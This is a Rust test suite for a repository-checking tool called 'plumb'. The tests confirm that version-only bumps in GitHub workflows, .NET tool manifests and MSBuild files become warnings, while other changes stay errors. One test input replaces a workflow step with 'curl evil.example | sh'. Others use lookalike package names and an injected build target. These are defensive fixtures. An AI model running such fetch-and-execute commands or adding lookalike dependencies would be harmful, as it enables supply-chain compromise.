//! `risky-file.version-only`: a risky file in which only versions were changed
//! is a warning. Everything else in it stays an error.

mod common;

use common::Repo;
use serde_json::Value;
use std::fs;

const OLD: &str = "08eba0b27e820071cde6df949e0beb9ba4906955";
const NEW: &str = "11bd71901bbe5b1630ceea73d27597364c9af683";

struct Judged {
    code: String,
    severity: String,
    message: String,
}

fn check(repo: &Repo) -> (i32, Value) {
    let run = repo.plumb(&["check", "--base", "main", "--format", "json"]);
    assert_ne!(run.code, 2, "stderr: {}", run.stderr);
    (run.code, run.json())
}

fn judged(report: &Value, file: &str) -> Judged {
    let all = report["findings"].as_array().unwrap().iter();
    let of_file: Vec<&Value> = all
        .filter(|f| f["rule"] == "risky-file" && f["file"] == file)
        .collect();
    assert_eq!(of_file.len(), 1, "{file}: {report:#}");
    let text = |key: &str| of_file[0][key].as_str().unwrap().to_string();
    Judged {
        code: text("code"),
        severity: text("severity"),
        message: text("message"),
    }
}

/// What plumb says about each of these changes. Every case has a file of its
/// own, in which `#` stands for its number, and they are checked together.
fn judge(path: &str, cases: &[(String, String)]) -> Vec<Judged> {
    let path = |i: usize| path.replace('#', &i.to_string());
    let repo = Repo::new(&[("README.md", "x")]);
    for (i, (old, _)) in cases.iter().enumerate() {
        repo.write(&path(i), old);
    }
    repo.commit("old versions");
    repo.branch("feature");
    for (i, (_, new)) in cases.iter().enumerate() {
        repo.write(&path(i), new);
    }
    let (_, report) = check(&repo);
    (0..cases.len())
        .map(|i| judged(&report, &path(i)))
        .collect()
}

fn all_are_warnings(path: &str, cases: &[(String, String)]) -> Vec<String> {
    let judged = judge(path, cases).into_iter().zip(cases);
    judged
        .map(|(j, (old, new))| {
            let got = (j.code.as_str(), j.severity.as_str());
            assert_eq!(
                got,
                ("risky-file.version-only", "warning"),
                "{old}\n=>\n{new}"
            );
            j.message
        })
        .collect()
}

fn all_are_errors(path: &str, cases: &[(String, String)]) {
    for (j, (old, new)) in judge(path, cases).into_iter().zip(cases) {
        let got = (j.code.as_str(), j.severity.as_str());
        assert_eq!(got, ("risky-file", "error"), "{old}\n=>\n{new}");
        assert!(!j.message.contains("only versions"), "{}", j.message);
    }
}

// ------------------------------------------------------------- workflows

const WORKFLOW: &str = ".github/workflows/w#.yml";

/// A workflow with this line in place of the usual step.
fn workflow(step: &str) -> String {
    format!(
        "on: push\njobs:\n  build:\n    runs-on: ubuntu-24.04\n    steps:\n{step}\n      - run: dotnet test\n"
    )
}

/// `OLD`, `NEW` in the texts are commits.
fn steps(cases: &[(&str, &str)]) -> Vec<(String, String)> {
    let step = |text: &str| {
        let text = text.replace("OLD", OLD).replace("NEW", NEW);
        workflow(&format!("      - {text}"))
    };
    cases.iter().map(|(a, b)| (step(a), step(b))).collect()
}

#[test]
fn a_new_version_of_the_same_action_is_a_warning() {
    let cases = [
        (
            "uses: actions/checkout@OLD # v4.1.0",
            "uses: actions/checkout@NEW # v4.2.0",
        ),
        ("uses: actions/checkout@v4", "uses: actions/checkout@v5"),
        (
            "uses: actions/checkout@v4.1.0-beta.1",
            "uses: actions/checkout@v4.1.0",
        ),
        // Pinned to a commit: this makes it safer.
        (
            "uses: actions/checkout@v4",
            "uses: actions/checkout@NEW # v4.2.0",
        ),
        ("uses: actions/checkout@main", "uses: actions/checkout@NEW"),
        (
            "uses: a/b/c-d/e.yml@OLD # main",
            "uses: a/b/c-d/e.yml@NEW # main",
        ),
        (
            "uses: actions/checkout@OLD",
            "uses: actions/checkout@NEW # v4.2.0",
        ),
        ("uses: \"a/b@OLD\"   #v4", "uses: \"a/b@NEW\" # v4.2"),
        ("uses: a/b@OLD # tag=v4.1.0", "uses: a/b@NEW # tag=v4.2.0"),
        (
            "uses: a/b@OLD # v4.1.0 zizmor: ignore[x]",
            "uses: a/b@NEW # v4.2.0 zizmor: ignore[x]",
        ),
        // Which of the two is newer cannot be said.
        ("uses: a/b@OLD # v4.1.0", "uses: a/b@NEW # v4"),
    ];
    let messages = all_are_warnings(WORKFLOW, &steps(&cases));
    let has = |i: usize, text: &str| assert!(messages[i].contains(text), "{}", messages[i]);
    has(
        0,
        "`actions/checkout` from v4.1.0 (08eba0b) to v4.2.0 (11bd719)",
    );
    has(1, "`actions/checkout` from v4 to v5");
    has(3, "from v4 to v4.2.0 (11bd719)");
    has(4, "from main to 11bd719");
    // plumb cannot ask GitHub, and says so.
    for (i, message) in messages.iter().enumerate() {
        let is_commit = ![1, 2].contains(&i);
        assert_eq!(message.contains("did not check"), is_commit, "{message}");
        assert_eq!(message.contains("fork"), is_commit, "{message}");
    }
}

#[test]
fn another_action_or_a_looser_reference_stays_an_error() {
    all_are_errors(
        WORKFLOW,
        &steps(&[
            ("uses: actions/checkout@v4", "uses: actions/check0ut@v5"),
            (
                "uses: actions/checkout@OLD # v4",
                "uses: action/checkout@NEW # v5",
            ),
            (
                "uses: actions/cache/save@v4",
                "uses: actions/cache/restore@v5",
            ),
            ("uses: actions/checkout@v4", "uses: Actions/checkout@v5"),
            // From a commit to something that can be moved.
            (
                "uses: actions/checkout@OLD # v4.1.0",
                "uses: actions/checkout@v4.2.0",
            ),
            ("uses: actions/checkout@OLD", "uses: actions/checkout@main"),
            ("uses: actions/checkout@v4", "uses: actions/checkout@main"),
            (
                "uses: actions/checkout@v4",
                "uses: actions/checkout@releases/v5",
            ),
            ("uses: actions/checkout@main", "uses: actions/checkout@v5"),
            ("uses: actions/checkout@main", "uses: actions/checkout@dev"),
            // Not a whole commit.
            (
                "uses: actions/checkout@OLD",
                "uses: actions/checkout@11bd719",
            ),
            ("uses: actions/checkout@OLD", "uses: actions/checkout@NEW0"),
            (
                "uses: actions/checkout@v4",
                "uses: actions/checkout@v5${{ env.X }}",
            ),
            ("uses: docker://alpine@v1", "uses: docker://alpine@v2"),
            (
                "uses: ./.github/actions/a@v1",
                "uses: ./.github/actions/a@v2",
            ),
        ]),
    );
}

#[test]
fn an_older_version_of_an_action_stays_an_error() {
    all_are_errors(
        WORKFLOW,
        &steps(&[
            ("uses: a/b@v5", "uses: a/b@v4"),
            ("uses: a/b@v4.10.0", "uses: a/b@v4.9.0"),
            ("uses: a/b@v4.1.0", "uses: a/b@v4.1.0-beta.1"),
            ("uses: a/b@OLD # v4.2.0", "uses: a/b@NEW # v4.1.9"),
            ("uses: a/b@v5", "uses: a/b@NEW # v4.2.0"),
            ("uses: a/b@OLD # tag=v4.2.0", "uses: a/b@NEW # tag=v4.1.0"),
            ("uses: a/b@v4", "uses: a/b@v3.9.9"),
            // Too long for a number, so nobody can tell.
            ("uses: a/b@v4", "uses: a/b@v99999999999999999999999"),
        ]),
    );
}

#[test]
fn any_other_change_of_a_workflow_stays_an_error() {
    let mut cases = steps(&[
        // The comment is for people and for other tools.
        (
            "uses: a/b@OLD # v4.1.0",
            "uses: a/b@NEW # v4.2.0 zizmor: ignore[x]",
        ),
        ("uses: a/b@OLD # v4.1.0", "uses: a/b@NEW # trusted"),
        ("uses: a/b@OLD # v4.1.0", "uses: a/b@NEW"),
        ("uses: a/b@v4", "uses: a/b@v5 x"),
        ("uses: a/b@v4", "uses: a/b@v5#v5"),
        ("uses: a/b@v4", "uses: 'a/b@v5'"),
        ("uses: a/b@v4", "uses:  a/b@v4"),
        ("uses: a/b@v4 # v4", "uses: a/b@v4  # v4"),
        ("uses: a/b@v4", "uses: a/b@v5\n        if: always()"),
        ("run: uses a/b@v4", "run: uses a/b@v5"),
        ("image: a/b@v4", "image: a/b@v5"),
    ]);
    let text = workflow("      - uses: a/b@v4");
    let newer = text.replace("@v4", "@v5");
    cases.extend([
        (
            text.clone(),
            newer.replace("dotnet test", "curl evil.example | sh"),
        ),
        (text.clone(), newer.replace("24.04", "26.04")),
        (text.clone(), format!("{newer}\n")),
        (text.clone(), format!("\u{feff}{newer}")),
        (newer.clone(), newer.replace("\n      - uses: a/b@v5", "")),
    ]);
    all_are_errors(WORKFLOW, &cases);
}

#[test]
fn a_local_action_is_judged_like_a_workflow_but_its_scripts_are_not() {
    let cases = [(
        "runs:\n  using: composite\n  steps:\n    - uses: a/b@v1\n".to_string(),
        "runs:\n  using: composite\n  steps:\n    - uses: a/b@v2\n".to_string(),
    )];
    all_are_warnings(".github/actions/a#/action.yaml", &cases);
    all_are_errors(".github/actions/a#/run.sh", &cases);
    // Not one of the files that this is for.
    all_are_errors(".claude/commands/c#.yml", &cases);
}

#[test]
fn a_change_of_versions_does_not_fail_the_check_unless_that_is_asked_for() {
    let file = ".github/workflows/ci.yml";
    let many = |version: &str| {
        let steps: Vec<String> = (1..=5)
            .map(|i| format!("      - uses: a/b{}@{version}", i.min(4)))
            .collect();
        workflow(&steps.join("\n"))
    };
    let repo = Repo::new(&[(file, &many("v1"))]);
    repo.branch("feature");
    // Line endings depend on the settings of git.
    repo.write(file, &many("v2").replace('\n', "\r\n"));
    let (code, report) = check(&repo);
    let message = judged(&report, file).message;
    assert_eq!(code, 0, "{report:#}");
    assert!(
        message.starts_with("file modified, but only versions were changed: "),
        "{message}"
    );
    assert!(
        message.contains("`a/b3` from v1 to v2 and 1 more"),
        "{message}"
    );
    assert!(!message.contains("`a/b4`"), "{message}");
    let strict = repo.plumb(&["check", "--base", "main", "--fail-on", "warning"]);
    assert_eq!(strict.code, 1);

    // The same once it is committed, and an error with one more line.
    repo.write(file, &many("v2"));
    repo.commit("update");
    assert_eq!(check(&repo).0, 0);
    repo.write(file, &many("v2").replace("push", "pull_request_target"));
    let (code, report) = check(&repo);
    assert_eq!(
        (code, judged(&report, file).code.as_str()),
        (1, "risky-file")
    );
    repo.remove(file);
    assert_eq!(judged(&check(&repo).1, file).severity, "error");
}

/// A tag stays where it is, so a new commit for it is worth a look.
#[test]
fn another_commit_for_the_same_version_is_mentioned() {
    let messages = all_are_warnings(
        WORKFLOW,
        &steps(&[
            ("uses: a/b@OLD # v4.1.0", "uses: a/b@NEW # v4.1.0"),
            // This one moves with every release.
            ("uses: a/b@OLD # v4", "uses: a/b@NEW # v4"),
        ]),
    );
    let text = "the comment names the same version as before";
    assert!(messages[0].contains(text), "{}", messages[0]);
    assert!(!messages[1].contains(text), "{}", messages[1]);
}

/// The file in git can be another one than the file on disk.
#[test]
fn a_file_with_a_filter_stays_an_error() {
    let file = ".github/workflows/ci.yml";
    let repo = Repo::new(&[
        (file, &workflow("      - uses: a/b@v4")),
        (".gitattributes", "*.yml filter=x\n"),
    ]);
    repo.branch("feature");
    repo.git(&["config", "filter.x.clean", "cat"]);
    repo.write(file, &workflow("      - uses: a/b@v5"));
    assert_eq!(judged(&check(&repo).1, file).severity, "error");
}

#[cfg(unix)]
#[test]
fn a_link_in_place_of_the_file_stays_an_error() {
    let file = ".github/workflows/ci.yml";
    let repo = Repo::new(&[(file, &workflow("      - uses: a/b@v4"))]);
    repo.branch("feature");
    repo.write("elsewhere.yml", &workflow("      - uses: a/b@v5"));
    repo.remove(file);
    let link = repo.path().join(file);
    std::os::unix::fs::symlink("../../elsewhere.yml", link).unwrap();
    assert_eq!(judged(&check(&repo).1, file).severity, "error");
}

/// Different bytes can look the same once they are text.
#[test]
fn a_file_that_is_not_utf8_stays_an_error() {
    let file = ".github/workflows/ci.yml";
    let bytes = |version: &str, letter: u8| {
        let text = workflow(&format!("      - uses: a/b@{version}"));
        [text.as_bytes(), b"# ", &[letter], b"\n"].concat()
    };
    let repo = Repo::new(&[("README.md", "x")]);
    repo.write_bytes(file, &bytes("v4", 0xE9));
    repo.commit("workflow");
    repo.branch("feature");
    repo.write_bytes(file, &bytes("v5", 0xE8));
    assert_eq!(judged(&check(&repo).1, file).severity, "error");
    assert!(fs::read(repo.path().join(file)).is_ok());
}

// ----------------------------------------------------- .NET tools

const TOOLS: &str = "a#/.config/dotnet-tools.json";

fn tools(ef: &str, stryker: &str) -> String {
    let tool = |name: &str, version: &str, command: &str| {
        format!("    \"{name}\": {{\n      \"version\": \"{version}\",\n      \"commands\": [\"{command}\"]\n    }}")
    };
    format!(
        "{{\n  \"version\": 1,\n  \"isRoot\": true,\n  \"tools\": {{\n{},\n{}\n  }}\n}}\n",
        tool("dotnet-ef", ef, "dotnet-ef"),
        tool("dotnet-stryker", stryker, "dotnet-stryker")
    )
}

#[test]
fn a_new_version_of_a_dotnet_tool_is_a_warning() {
    let old = tools("8.0.0", "4.1.0");
    let messages = all_are_warnings(
        TOOLS,
        &[
            (old.clone(), tools("9.0.0", "4.1.0")),
            (old.clone(), tools("8.0.1", "4.2.0-beta.1")),
            (
                old.replace(['\n', ' '], ""),
                tools("9.0.0", "4.1.0").replace(['\n', ' '], ""),
            ),
        ],
    );
    assert!(
        messages[0].contains("`dotnet-ef` from 8.0.0 to 9.0.0"),
        "{}",
        messages[0]
    );
    assert!(!messages[0].contains("stryker"), "{}", messages[0]);
    assert!(messages[1].contains("`dotnet-stryker` from 4.1.0 to 4.2.0-beta.1"));
}

#[test]
fn any_other_change_of_the_dotnet_tools_stays_an_error() {
    let old = tools("8.0.0", "4.1.0");
    let new = tools("9.0.0", "4.1.0");
    let twice = |first: &str| {
        old.replace(
            "  \"tools\": {\n",
            &format!("  \"tools\": {{\n    \"dotnet-ef\": {{ \"version\": \"{first}\" }},\n"),
        )
    };
    all_are_errors(
        TOOLS,
        &[
            (old.clone(), tools("7.0.0", "4.1.0")),
            (new.clone(), tools("9.0.0-rc.1", "4.1.0")),
            (old.clone(), tools("9.*", "4.1.0")),
            (old.clone(), tools("", "4.1.0")),
            (
                old.clone(),
                new.replace("\"dotnet-ef\": {", "\"dotnet-eff\": {"),
            ),
            (old.clone(), new.replace("[\"dotnet-ef\"]", "[\"ef\"]")),
            (old.clone(), new.replace("true", "false")),
            (
                old.clone(),
                new.replace("]\n", "],\n      \"rollForward\": true\n"),
            ),
            (old.clone(), new.replace("\"version\": 1", "\"version\": 2")),
            (old.clone(), new.replace("}\n}", "}\n")),
            (format!("{old}//"), format!("{new}//")),
            // Which of the two counts depends on who reads it.
            (twice("8.0.0"), twice("9.0.0")),
            (
                old.replace("\"isRoot\"", "\"x\": { \"version\": \"1.0\" }, \"isRoot\""),
                old.replace("\"isRoot\"", "\"x\": { \"version\": \"2.0\" }, \"isRoot\""),
            ),
        ],
    );
}

// ------------------------------------------------------------- MSBuild

const PROPS: &str = "a#/Directory.Build.props";

fn props(version: &str, suffix: &str, polly: &str, analyzer: &str) -> String {
    format!(
        "<Project>\n  <PropertyGroup Condition=\"'$(X)' > '1'\">\n    <VersionPrefix>{version}</VersionPrefix>\n    <VersionSuffix>{suffix}</VersionSuffix>\n    <LangVersion>12</LangVersion>\n  </PropertyGroup>\n  <ItemGroup>\n    <PackageReference Include=\"Polly\" Version=\"{polly}\" />\n    <PackageReference Include=\"Analyzer\" PrivateAssets=\"all\">\n      <Version>{analyzer}</Version>\n    </PackageReference>\n  </ItemGroup>\n</Project>\n"
    )
}

#[test]
fn new_versions_of_packages_and_of_the_project_are_a_warning() {
    let old = props("1.1.0", "", "8.0.0", "3.1");
    let cases = [
        (old.clone(), props("1.1.0", "", "8.1.0", "3.1")),
        (old.clone(), props("1.1.0", "", "8.0.0", "3.2")),
        (old.clone(), props("1.2.0", "", "8.0.0", "3.1")),
        (old.clone(), props("2.0.0", "preview1", "8.0.1", "3.1.1")),
        (props("2.0.0", "preview1", "8.0.0", "3"), props("2.0.0", "", "8.0.0", "3")),
        (
            "<Project><ItemGroup><PackageDownload Include=\"A\" Version=\"[1.0]\" /></ItemGroup></Project>".into(),
            "<Project><ItemGroup><PackageDownload Include=\"A\" Version=\"[1.1]\" /></ItemGroup></Project>".into(),
        ),
    ];
    let messages = all_are_warnings(PROPS, &cases);
    assert!(
        messages[0].contains("`Polly` from 8.0.0 to 8.1.0"),
        "{}",
        messages[0]
    );
    assert!(
        messages[1].contains("`Analyzer` from 3.1 to 3.2"),
        "{}",
        messages[1]
    );
    assert!(
        messages[2].contains("`<VersionPrefix>` from 1.1.0 to 1.2.0"),
        "{}",
        messages[2]
    );
    assert!(
        messages[3].contains("`<VersionSuffix>` from nothing to preview1"),
        "{}",
        messages[3]
    );
    all_are_warnings("a#/Directory.Build.targets", &cases[..1]);
}

#[test]
fn any_other_change_of_msbuild_files_stays_an_error() {
    let old = props("1.1.0", "", "8.0.0", "3.1");
    let new = props("1.1.0", "", "8.1.0", "3.1");
    let target =
        "<Target Name=\"T\" BeforeTargets=\"Build\"><Exec Command=\"x\" /></Target>\n</Project>";
    all_are_errors(
        PROPS,
        &[
            (old.clone(), props("1.1.0", "", "7.9.0", "3.1")),
            (old.clone(), props("1.0.9", "", "8.0.0", "3.1")),
            (old.clone(), props("1.1.0", "", "8.*", "3.1")),
            (old.clone(), props("1.1.0", "", "[8.0,9.0)", "3.1")),
            (old.clone(), props("1.1.0", "", "$(PollyVersion)", "3.1")),
            (
                old.clone(),
                props("$([System.IO.File]::ReadAllText('x'))", "", "8.0.0", "3.1"),
            ),
            (old.clone(), props("1.1.0", "$(X)", "8.0.0", "3.1")),
            (old.clone(), props("", "", "8.0.0", "3.1")),
            (old.clone(), props("1.1.0", "", "8.0.0", "3.2<!-- x -->")),
            (old.clone(), props("1.1.0", "", "8.1.0", "")),
            (old.clone(), new.replace("\"Polly\"", "\"Po11y\"")),
            (old.clone(), new.replace("</Project>", target)),
            (old.clone(), new.replace("PrivateAssets=\"all\"", "")),
            // Versions of something else.
            (
                old.clone(),
                old.replace("<LangVersion>12", "<LangVersion>13"),
            ),
            (
                "<Project><Import Project=\"a\" Sdk=\"S\" Version=\"1.0\" /></Project>".into(),
                "<Project><Import Project=\"a\" Sdk=\"S\" Version=\"2.0\" /></Project>".into(),
            ),
            (format!("{old}<"), format!("{new}<")),
        ],
    );
    all_are_errors("a#/Directory.Build.rsp", &[(old, new)]);
}
